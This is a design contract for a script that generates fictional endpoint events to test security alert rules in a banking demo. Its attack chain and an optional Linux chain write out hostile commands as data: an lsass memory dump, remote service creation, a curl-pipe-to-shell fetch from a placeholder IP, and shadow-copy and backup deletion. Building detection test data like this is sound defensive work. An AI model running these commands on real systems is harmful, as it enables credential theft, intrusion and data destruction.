# Security scenarios (contract for scripts/generate_data.py)

Reference implementation to adapt: `../alert-zero-demo/scripts/generate_data.py` (same helpers, ECS shapes, bulk `create` into endpoint data streams). Only names, IPs, counts and timing change. All IPs are RFC 5737 documentation ranges or private 10.30.0.0/16. TLP:CLEAR, entirely fictional.

## Common rules

- Data streams: `logs-endpoint.events.process-default`, `.network-default`, `.file-default`, `.library-default`, `.api-default`. Use `create` bulk actions.
- User domain: `bank` (`user.domain`), for example `user.name: jdoe`, `user.domain: bank`.
- Every synthetic document carries `labels.fp_group` (false positives only) or `labels.hunt_seed`; chain documents carry no label.
- Timestamps: oldest to newest within the spread window; default `--spread-minutes 45`, last event 30 seconds before the run. Chain 1 occupies frac 0.00 to 1.00 of its own window (see below); FP events use uniform random timestamps over the whole window; hunt events are spread over the last 48 hours.
- Rule engines run about every 5 minutes; expect alerts within 5 to 10 minutes.

## Attack chain 1: phishing to credential theft to lateral movement (about 15 events)

Hosts: `WIN-PAY-04` (payments workstation, 10.30.4.44, Windows 10 Pro 22H2) then `WIN-CARD-01` (card ops file server, 10.30.4.15). User `jdoe` (`bank`). Window: place all chain events in the first 20 minutes of the spread window so it finishes before the FP bulk ends (frac 0.00 to 0.45 of a 45 minute window); timings below are relative to the start.

| t (min) | host | event | key fields |
|---|---|---|---|
| 0.0 | WIN-PAY-04 | process start `OUTLOOK.EXE` | parent explorer.exe, user jdoe |
| 1.5 | WIN-PAY-04 | process start `WINWORD.EXE` | parent OUTLOOK.EXE, args `/n C:\Users\jdoe\AppData\Local\Microsoft\Windows\INetCache\Content.Outlook\Payment_Remittance_Q3.docm` |
| 2.5 | WIN-PAY-04 | process start `powershell.exe` | parent WINWORD.EXE, args `-nop -w hidden -enc <base64 utf-16le of "Write-Output 'bank demo'">` |
| 2.8 | WIN-PAY-04 | library load `System.Management.Automation.ni.dll` | process powershell.exe |
| 3.5 | WIN-PAY-04 | network egress 10.30.4.44 -> 203.0.113.50:443 | process powershell.exe |
| 4.5 | WIN-PAY-04 | file creation `C:\Users\jdoe\AppData\Local\Temp\svcupdate.exe` | process powershell.exe, `file.Ext.header_bytes` 4d5a9000... (MZ) |
| 6.0 | WIN-PAY-04 | process start `svcupdate.exe` | unsigned, parent powershell.exe |
| 8.5 | WIN-PAY-04 | api call OpenProcess on `lsass.exe` (pid 712) | process svcupdate.exe, `process.Ext.api.name: OpenProcess`, granted access 0x1fffff |
| 9.5 | WIN-PAY-04 | process start `rundll32.exe` | args `C:\Windows\System32\comsvcs.dll, MiniDump 712 C:\Users\jdoe\AppData\Local\Temp\lsass.dmp full`, parent svcupdate.exe |
| 13.8 | WIN-PAY-04 | process start `sc.exe` | args `\\WIN-CARD-01 create updsvc binPath= C:\Windows\Temp\svcupdate.exe start= auto` |
| 14.3 | WIN-PAY-04 | network egress 10.30.4.44 -> 10.30.4.15:445 | process sc.exe |
| 14.3 | WIN-CARD-01 | network ingress 10.30.4.44 -> 10.30.4.15:445 | |
| 14.5 | WIN-CARD-01 | file creation `C:\Windows\Temp\svcupdate.exe` | written via SMB |
| 15.0 | WIN-CARD-01 | process start `PSEXESVC.exe` | parent services.exe, user SYSTEM |
| 16.0 | WIN-CARD-01 | process start `svcupdate.exe` | parent services.exe, unsigned, user SYSTEM |

Expected rules (names as in `prebuilt-rules.json`): Suspicious MS Outlook Child Process; Suspicious MS Office Child Process; PowerShell Suspicious Payload Encoded and Compressed; LSASS Process Access via Windows API / Potential Credential Access via Windows Utilities; Remote Execution via File Shares; Remotely Started Services via RPC; Service Command Lateral Movement.

## False-positive groups: `--fp-count 200` = about 300 events

`fp(count)` splits `count` primary events over four groups (n = 50 each); the vulnerability scanner and developer installer groups emit two documents per iteration. Every document has `labels.fp_group`, `labels.change_ticket` (format `CHG%07d`, 40000 to 49999) and `labels.benign_context`.

| Group | `labels.fp_group` | Iterations | Documents | Hosts | User | Process / parent | Rules expected |
|---|---|---|---|---|---|---|---|
| Admin scripts | `admin-scripts` | 50 | 50 process | `WIN-IT-01..40` or `WIN-DEPLOY-01..40` (random, IP 10.30.10-30.x) | `svc-deploy` (`bank`), `user.id` S-1-5-21-1004336348-1177238915-682003330-1105 | `powershell.exe -NoProfile -NonInteractive -ExecutionPolicy Bypass -enc <base64>`, cwd `C:\Windows\CCM\SystemTemp`, parent `ccmexec.exe` (`C:\Windows\CCM\ccmexec.exe`) or `ansible-runner.exe` (`C:\ProgramData\Ansible\bin\`) | PowerShell Suspicious Payload Encoded and Compressed; Suspicious PowerShell Engine ImageLoad; Suspicious Windows Powershell Arguments |
| Vulnerability scanner | `vuln-scanner` | 50 | 50 network + 50 process | scanner `scanner01` (198.51.100.77, source of network events); targets `WIN-SRV-01..25` (10.30.1-9.x) | `svc-scan` (`bank`) | network from `nessusd.exe` (`C:\Program Files\Tenable\Nessus\nessusd.exe -q`) to random port from 21,22,23,25,80,135,139,389,443,445,1433,3306,3389,5985,8080; process on target: `cmd.exe /c whoami /all`, `cmd.exe /c net group "Domain Admins" /domain`, `nltest.exe /dclist:bank`, `cmd.exe /c ipconfig /all`, parent `nessusd.exe` | Potential Network Scan Executed From Host; Potential Port Scanning Activity from Compromised Host |
| Backup jobs | `backup-jobs` | 50 | 50 process | `BKP-SRV-01..06` (10.30.50.x) | `svc_backup` (`bank`) | `vssadmin.exe delete shadows /for=C: /oldest /quiet`, `vssadmin.exe delete shadows /all /quiet`, `wbadmin.exe delete catalog -quiet`, `wmic.exe shadowcopy delete /nointeractive`; parent `veeamagent.exe` (`C:\Program Files\Veeam\Endpoint Backup\veeamagent.exe`, args `/job:nightly`) | Volume Shadow Copy Deleted or Resized via VssAdmin; Volume Shadow Copy Deletion via WMIC; Backup Deletion with Wbadmin |
| Developer installers | `dev-installers` | 50 | 50 process + 50 file | `BLD-LNX-01..08` (Ubuntu 22.04, 10.30.60.x) | `dev-ci` (no domain) | `bash -c "curl -fsSL <url> | bash -s -- --change CHG..."` with url one of `https://get.docker.example/install.sh`, `https://artifacts.bank.example/tools/setup.sh`, `https://deb.nodesource.example/setup_20.x`; parent `bash` or `sshd` (`sshd: dev-ci@pts/0`); file creation `/etc/cron.d/build-cleanup-<last 4 ticket digits>` | File Downloaded by Curl/Wget and Piped to Interpreter; Cron Job Created or Modified; Suspicious CronTab Creation or Modification |

Totals: 50 + 100 + 50 + 100 = 300 documents. `false-positive-actions.json` KQL queries select by exactly these host, user and parent names; if the generator changes any name, update that file.

## Hunt seed (no rule fires)

Renamed bitsadmin per `threat-report.json`: `svcsync.exe` (`process.pe.original_file_name: bitsadmin.exe`) in `C:\Users\<user>\AppData\Local\Temp\`, parent `cmd.exe`, args `/transfer job<100-999> /download /priority foreground http://<domain>/<file> <temp path><file>`. Hosts: `WIN-PAY-04` (user jdoe, 10.30.4.44) and `WIN-CARD-01` (user `svc_cardops`, 10.30.4.15); 3 to 6 executions per host over the last 48 hours (first one within 1 to 4 hours); each with a process start, a network event to port 80 (destination one of 203.0.113.45, 198.51.100.77) and a `.dat` file creation (about 30 documents). Label `labels.hunt_seed: renamed_bitsadmin`. Domains: `cdn-update.stage.example`, `pkg-sync.stage.example`.

## Chain 2 (optional, Linux)

Use the real Defend EC2 host (Host B) for a short Linux persistence demo, or `--include-chain2-synthetic`: host `linux-synth-01` (10.30.70.5, user `ubuntu`): `curl -s http://203.0.113.50/x.sh | sh`, `/etc/cron.d/sysupdate` creation, backup deletion via `find /var/backups -delete`, ten `.locked` file renames under `/srv/data`. Rules: Cron Job Created or Modified; Systemd Service Created; Potential Linux Ransomware Note Creation Detected.

## Acceptance numbers

At least 60 alerts in 10 minutes covering every FP group and the chain; alert-zero-demo reached this with the same 300-document load. Report actual versus target by querying `.alerts-security.alerts-default`.
